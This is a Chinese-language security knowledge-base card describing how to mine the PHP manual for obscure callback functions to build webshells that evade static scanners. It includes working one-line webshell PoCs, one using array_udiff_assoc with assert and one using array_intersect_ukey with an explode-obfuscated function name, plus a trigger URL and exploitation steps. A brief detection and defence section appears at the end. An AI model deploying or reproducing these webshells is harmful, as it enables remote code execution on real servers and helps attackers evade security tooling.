---
id: web-php-rce-webshell-callback-sink-mining-manual-keywords
title: PHP 回调型后门 sink 挖掘：按 callable / mixed $options / handler / callback / invoke 五关键词翻 PHP 手册，用冷门回调函数绕过传统 Webshell 查杀
type: scenario
domain: web
path: web/php/rce
technique: php-callback-sink-mining-manual-keywords
tags:
- php
- webshell
- av-bypass
- callback
- sink-mining
- php-manual
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1460
  verified_at: '2026-12-21T06:57:28+08:00'
  notes: 已对照原文（含20张截图）核对：五关键词（callable/mixed options/handler/callback/invoke）挖 sink 方法、array_udiff_assoc+assert 一句话绕过三款客户端查杀与两个在线平台（仅刻意放置的 eval 一句话被检出）、array_intersect_ukey 加 explode 分词变体均与原文一致；PoC 密码占位改为 pw0rd。dedup 候选均为 related 非同链。未实机复现。
url: /docs/web/php/rce/web-php-rce-webshell-callback-sink-mining-manual-keywords/
draft: false
kb_aliases:
- PHP 回调函数后门挖掘
- callable 关键词找后门函数
- 冷门回调函数一句话
- 函数机 回调
- mixed options handler callback invoke
---

## 一句话结论

PHP 一句话木马必须把请求字符串当代码执行（eval/assert/正则 /e/文件包含等"函数机"），直接出现这些函数会被查杀；而凡接受 `callable` 形参的 PHP 函数都能把传入的函数名隐式调用，于是可把 sink 换成"冷门、未被规则库频繁收录"的回调函数（如 array_udiff_assoc、array_intersect_ukey、array_intersect_uassoc），并按 `callable`、`mixed $options`、`handler`、`callback`、`invoke` 五个关键词在 PHP 手册里系统挖掘新候选——原文用 array_udiff_assoc + assert 构造的一句话绕过了三款客户端查杀工具与两个在线查杀平台（只有刻意放置的 eval 一句话被检出）。

## 原理

- **"函数机"**：把字符串当 PHP 代码执行的函数——eval、assert（PHP 7.2 之前接受字符串）、preg_replace /e、mb_ereg_replace /e、preg_filter、include/require 家族等。原文称只要直接出现"函数机"，部分查杀软件就会报警。
- **回调函数当函数机**：`array_udiff_assoc(array($_REQUEST[$password]), array(1), "assert")` 在比较数组元素时以元素为参数调用第三个参数（callable）assert，元素就是请求里的 PHP 代码 → 等价于 `assert($_REQUEST[$password])`，而源码里没有 eval/assert 的直接语句结构。
- **挖掘方法（原文五关键词）**：在 PHP 手册中检索参数带 `callable` 的函数；另外 `mixed $options`（如 filter_var 的 options 可带 callback）、`handler`（如 session_set_save_handler 的 callable 形参）、`callback`（如 mb_ereg_replace_callback）、`invoke`（如 ReflectionFunction::invoke）四个关键词也能搜出可当 sink 的函数。按此可找到大量冷门候选。
- **为什么有效**：查杀工具依赖"已披露后门函数"的特征/黑名单——已公开的 register_shutdown_function + assert 变体会被部分工具检出（原文实测某客户端工具报出）；而未被频繁披露的冷门回调（array_udiff_assoc 等）不在特征库中，稍加变形就能绕过基于特征/正则/黑名单的传统检测。
- **原文测试（2018）**：array_udiff_assoc 版一句话绕过三款客户端 Webshell 查杀工具（其中一款仅检出同目录刻意放的 eval 一句话）与两个在线查杀平台；array_intersect_ukey 版用 `explode(".","hello.ass.world.er.t")` 取下标拼回 "assert" 进一步去字面量。
- **边界**：只针对静态查杀；沙盒/动态试执行与深度学习检测仍可能检出（需叠加信息差手段，见关联卡）；PHP 7.2+ assert 不再按字符串执行；回调调用时 assert 会收到两个参数（元素与比较对象），需按函数签名安排数组元素。

## 触发条件

- 目标 PHP 环境保留可接受字符串代码的 sink（PHP <7.2 的 assert；或换用 system 等）；
- 查杀依赖关键字/特征/黑名单，未做动态沙盒；
- 一句话文件可落地、可被访问，请求参数可控。

## 利用步骤

1. 按五个关键词翻 PHP 手册，挑一个冷门、不常出现在 Webshell 样本里的 callable 形参函数；
2. 构造数组让待执行代码作为元素被比较器回调收到（如 `array_udiff_assoc(array($_REQUEST[$password]), array(1), "assert")`）；
3. 隐藏函数名字面量（explode 分片、XOR、hex 等）；
4. 请求 `?<password>=phpinfo();` 验证执行，客户端即可连接。

## PoC

```php
<?php
/* PHP 5 >= 5.4.0, PHP 7 */
$password = "pw0rd";
array_udiff_assoc(array($_REQUEST[$password]), array(1), "assert");
?>
```

```text
http://target/test.php?pw0rd=phpinfo();
```

函数名分片变体（原文 array_intersect_ukey 示例）：

```php
<?php
$password = "pw0rd";
$ch = explode(".","hello.ass.world.er.t");   // $ch[1].$ch[3].$ch[4] => "assert"
array_intersect_ukey(array($_REQUEST[$password] => 1), array(1), $ch[1].$ch[3].$ch[4]);
?>
```

## 变体与关联

- [[web-php-rce-webshell-obscure-callback-uintersect]]：同思路的另一个冷门 sink（array_uintersect_uassoc 比较器 + 异或隐藏函数名）。
- [[web-php-rce-webshell-uasort-comparator-callback]]、[[web-php-rce-webshell-register-shutdown-tick-function-callback]]、[[web-php-rce-webshell-array-walk-preg-replace-e]]、[[web-php-rce-webshell-array-filter-base64-callback-params]]、[[web-php-rce-filter-input-filter-callback-webshell]]：其他回调型 WebShell 手法。
- [[web-php-rce-webshell-sandbox-rename-fileinfo-differential-evasion]]、[[web-php-rce-webshell-header-derived-callback-sandbox-asymmetry]]：同文绕过沙盒/动态检测的两个手段。
- [[web-php-rce-webshell-environment-differential-evasion]]：环境差异免杀思路。

## 检测与防御

- 检测：对 `array_udiff_*`、`array_uintersect_*`、`array_intersect_u*` 等冷门 callable 函数出现在 Web 目录 PHP 文件中提高告警；AST 层面追踪"callable 形参被赋值为变量/字符串"的动态调用；不要只靠函数名黑名单。
- 防御：`disable_functions` 覆盖 assert/system/exec/passthru/call_user_func* 等；PHP 7.2+ / `zend.assertions=-1` 关闭断言字符串执行；上传目录禁解析，使用 AST/污点检测与运行时 RASP。
